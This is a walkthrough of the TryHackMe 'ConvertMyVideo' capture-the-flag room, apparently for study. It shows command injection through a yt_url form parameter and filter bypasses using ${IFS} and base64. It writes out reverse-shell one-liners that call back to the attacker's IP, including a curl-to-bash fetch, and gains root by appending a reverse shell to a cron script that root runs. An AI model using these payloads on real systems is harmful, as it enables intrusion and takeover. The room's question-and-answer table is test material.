# ConvertMyVideo

![72 ConvertMyVideo](../assets/convertmyvideo.jpg)

- **Room:** https://tryhackme.com/room/convertmyvideo
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** Boot2root / CTF — OS command injection in a video-to-MP3 converter, then privilege escalation via a root cron script
- **Creator:** Not stated on the room page
- **Official description:** "My Script to convert videos to MP3 is super secure"

## Learning objectives

- Enumerate a web service and spot where user input reaches a system command.
- Exploit OS command injection and work around input filtering (spaces and special characters).
- Turn command execution into an interactive reverse shell and stabilise it.
- Enumerate a Linux host for privilege-escalation paths, including scheduled tasks running as root.

## Tools used

Nmap for service enumeration, a browser plus Burp Suite (Proxy/Repeater, optionally Intruder) to intercept and replay the conversion request, Netcat for the reverse-shell listener, a simple Python HTTP server to stage payloads, and pspy (optionally linPEAS) on the target to watch processes and find the root-run script. Everything runs against the lab machine only — start it from the room page and use the IP it is assigned.

## Diagrams

### Attack chain

```mermaid
flowchart LR
    A[Recon<br/>nmap: 22 SSH, 80 Apache] --> B[Converter form<br/>POST yt_url]
    B -->|command injection<br/>;command; with ${IFS}| C[Code execution<br/>as www-data]
    C -->|reverse shell| D[Interactive shell<br/>stabilised TTY]
    D --> E[admin folder<br/>.htpasswd + flag.txt]
    D --> F[clean.sh in tmp<br/>run by root cron]
    F -->|append reverse shell,<br/>wait for cron| G[Root shell<br/>/root/root.txt]
```

*Diagram: one unsanitised parameter gives the foothold; a writable script that root executes on a schedule gives root. Diagram created for this writeup.*

### Why the injection works

```mermaid
flowchart TD
    A[yt_url value<br/>supplied by user] --> B{Validated or<br/>escaped?}
    B -->|No| C[Value pasted into<br/>a shell command<br/>youtube-dl ...]
    C --> D[Semicolons end the<br/>intended command]
    D --> E[Attacker's command<br/>runs as www-data]
    E --> F{Spaces filtered?}
    F -->|Yes| G[Use ${IFS} as<br/>the word separator]
    F -->|Special chars blocked| H[Base64-encode payload,<br/>decode and pipe to bash]
    G --> I[Reverse shell]
    H --> I
```

*Diagram: filtering spaces is not sanitisation — the shell has other ways to separate words, and encoding hides blocked characters entirely. Diagram created for this writeup.*

## Methodology

### 1. Recon

Start the lab machine, note its IP, and scan it:

```bash
nmap -sV -sC -p22,80 <target-ip>
# or a full scan:
nmap -sV -A -Pn -p- -T4 -sC <target-ip>
```

Only two services matter: SSH on port 22 and Apache (2.4.29, Ubuntu) on port 80. Browse to `http://<target-ip>/` — a single form asks for a video link to convert to MP3. Submit anything (even `1`) with the browser dev tools or Burp Suite watching, and you will see a POST request carrying a `yt_url` parameter. An invalid value makes the backend complain in a way that reveals it shells out to `youtube-dl` with your input. That is the whole vulnerability in outline: user input is being built into a shell command.

### 2. Confirming command injection

Send the POST request to Burp Repeater and experiment with the `yt_url` value. Plain input does nothing useful, but wrapping a command in semicolons — the shell's list operator, which ends one command and starts another — executes it:

```text
yt_url=;id;
yt_url=;ls;
```

The `ls` output reflected back in the response (the JSON `output` value) shows a folder named `admin` sitting next to the web app. That already answers the first question.

**Answer — "What is the name of the secret folder?": `admin`.**

### 3. Beating the space filter

Commands with spaces, such as `;ls -la;`, fail — spaces are stripped or rejected somewhere between the form encoding and the backend, and URL-encoding the space does not help. The workaround is `${IFS}`: IFS (Internal Field Separator) is the shell variable that defines how words are split, so the shell treats it as whitespace when it expands:

```text
yt_url=;ls${IFS}-la;
yt_url=;cat${IFS}admin/.htpasswd;
```

(Two literal tabs in place of a space have also been reported to work, but `${IFS}` is the reliable, repeatable form.) Some characters, notably `<` and `>`, are also blocked, which matters for a classic `bash -i >& /dev/tcp/...` reverse shell — the next step avoids sending them in the clear.

### 4. Reverse shell as www-data

Start a listener on your machine first:

```bash
nc -lvnp 8000
```

Then get the target to connect back. Two equivalent routes:

**Route A — Base64 the payload.** Encode a bash reverse shell on your machine, then have the injection decode and run it, with `${IFS}` wherever a space belongs:

```bash
echo 'bash -i >& /dev/tcp/<your-ip>/8000 0>&1' | base64
```

```text
yt_url=;echo${IFS}<base64-payload>|base64${IFS}-d|bash;
```

The blocked `<`/`>` characters only ever exist after decoding, on the target, so the filter never sees them.

**Route B — host a payload script.** Put the one-liner in `payload.sh`, serve the folder, and pull it down through the injection:

```bash
# attacker machine
python3 -m http.server 8000
```

```text
yt_url=;curl${IFS}http://<your-ip>:8000/payload.sh|bash;
```

Either way the listener catches a shell as `www-data`. Stabilise it into a proper TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then on your machine:
stty raw -echo && fg
# back in the shell:
reset
export TERM=xterm
```

### 5. The secret folder, its user, and the user flag

You land in the web root (`/var/www/html`). Look around:

```bash
pwd; ls -la
ls -la admin/
cat admin/.htpasswd
cat admin/flag.txt
```

Inside `admin/` there is a hidden `.htpasswd` file — Apache basic-auth credentials in `username:hash` form — and `flag.txt`. The username the second question wants is simply the part before the colon on the `.htpasswd` line; you do not need to crack the hash (and cracking it is a dead end — the flag is readable directly as `www-data` once you have a shell, no web login required).

**Answers — username: Verify in lab (`cut -d: -f1 admin/.htpasswd` in the shell prints it; it is not published in text in the walkthroughs checked). User flag: Verify in lab (`cat admin/flag.txt` from `/var/www/html`; the value is not published in text in the walkthroughs checked).**

### 6. Privilege escalation: the root cron script

Enumerate for escalation paths. The interesting file is in the web app's temp folder:

```bash
ls -la /var/www/html/tmp/
cat /var/www/html/tmp/clean.sh
```

`clean.sh` is writable by `www-data` (the account you already control). On its own that is just a writable file — the question is who runs it. Watch processes with pspy, staged from your HTTP server the same way as the payload:

```bash
# attacker machine: download pspy64 into the served folder
# target shell:
wget http://<your-ip>:8000/pspy64
chmod +x pspy64
./pspy64
```

Within a minute or so pspy shows `clean.sh` executing with UID 0 — a root cron job runs it on a schedule (the cron entry itself is not readable as `www-data`, which is why process watching finds what file enumeration cannot). A script root runs that you can edit is a root shell waiting for its next scheduled run. Append a reverse shell, start a second listener, and wait:

```bash
# attacker machine
nc -lvnp 9002
```

```bash
# target shell
echo 'sh -i >& /dev/tcp/<your-ip>/9002 0>&1' >> /var/www/html/tmp/clean.sh
```

Append (`>>`) rather than overwrite, so the script's original cleanup behaviour stays intact. When the cron job fires, the listener catches a root shell. Stabilise it the same way as before, then read the final flag:

```bash
id
cat /root/root.txt
```

**Answer — root flag: Verify in lab (`cat /root/root.txt` in the root shell; the value is not published in text in the walkthroughs checked).**

One shortcut exists but is not the intended path: the box is old enough to be vulnerable to PwnKit (the polkit `pkexec` flaw, CVE-2021-4034), which was disclosed after this room was published. Running a PwnKit binary also yields root, but the cron-script route above is what the room is built around.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is the name of the secret folder? | `admin` |
| 1 | What username is required to access the secret folder? | Verify in lab — in the `www-data` shell, `cut -d: -f1 /var/www/html/admin/.htpasswd` (username before the colon; value not published in text) |
| 1 | What is the user flag? | Verify in lab — `cat /var/www/html/admin/flag.txt` in the `www-data` shell (value not published in text) |
| 1 | What is the root flag? | Verify in lab — `cat /root/root.txt` in the root shell from the `clean.sh` cron escalation (value not published in text) |

Note: 4 entries (1 task) — 1 published answer and 3 "Verify in lab" values. Verification: the official room page at the URL above confirms the title, the description, the converter prompt ("You can convert your videos - Why don't you check it out!"), and exactly these four questions; the fetched room text does not state a difficulty, duration, creator, or learning objectives, so the creator field says so and the objectives above are derived from the room's tasks. Difficulty Medium, duration 75 min, and the slug `convertmyvideo` are verified against Bharat's completed-list card (2026-12-12), and Medium is also corroborated by multiple independent room listings. The `admin` folder answer is supported by two independent walkthroughs (one shows `admin` in the injected `ls` output, the other navigates into the admin folder for `.htpasswd` and `flag.txt`). The username and both flag values appear only in screenshots or not at all in the walkthroughs checked, so no values are claimed — each table row gives the exact command that prints the answer in the lab. Conflicts to be aware of: one walkthrough describes `clean.sh` as world-writable and runnable via `sudo -u root bash clean.sh`, while the more detailed walkthrough shows via pspy that it runs as UID 0 on a cron schedule and is owned/writable by `www-data`, with no readable cron entry — this writeup follows the pspy/cron version as the intended path and treats the sudo claim as unverified. The same detailed walkthrough also documents the PwnKit shortcut and notes it post-dates the room. Minor detail: the converted-MP3 path seen in dev tools (`/tmp/downloads/<id>.mp3`) 404s when browsed directly and is not needed for any answer.

## Key takeaways

- **Never build shell commands from user input** — the converter pasted `yt_url` into a `youtube-dl` command line, so a semicolon was all it took to run arbitrary commands as `www-data`. Pass arguments safely (exec-style, no shell) and allowlist what a URL may look like.
- **Blocklists lose** — filtering spaces was bypassed with `${IFS}`, and blocking `<`/`>` was bypassed by Base64-encoding the payload and decoding it on the target. If input reaches a shell, assume every character can be represented somehow.
- **Basic-auth files are not a vault** — `.htpasswd` sat inside the web root next to the flag it supposedly protected; once code execution landed, both were one `cat` away. Keep credential files and secrets outside the web root.
- **Writable + privileged execution = root** — `clean.sh` was editable by `www-data` and run by root cron; either property alone is a finding, together they are a scheduled root shell. Audit who can write every script a privileged job runs.
- **Watch processes, not just files** — the cron entry was unreadable, but pspy showed `clean.sh` running as UID 0. When enumeration of config files comes up empty, observe the running system.
- **Old boxes accumulate new holes** — PwnKit roots this machine too, but it is a patching lesson, not the designed path; note unintended routes without mistaking them for the room's lesson.

## Sources

- Official room: https://tryhackme.com/room/convertmyvideo
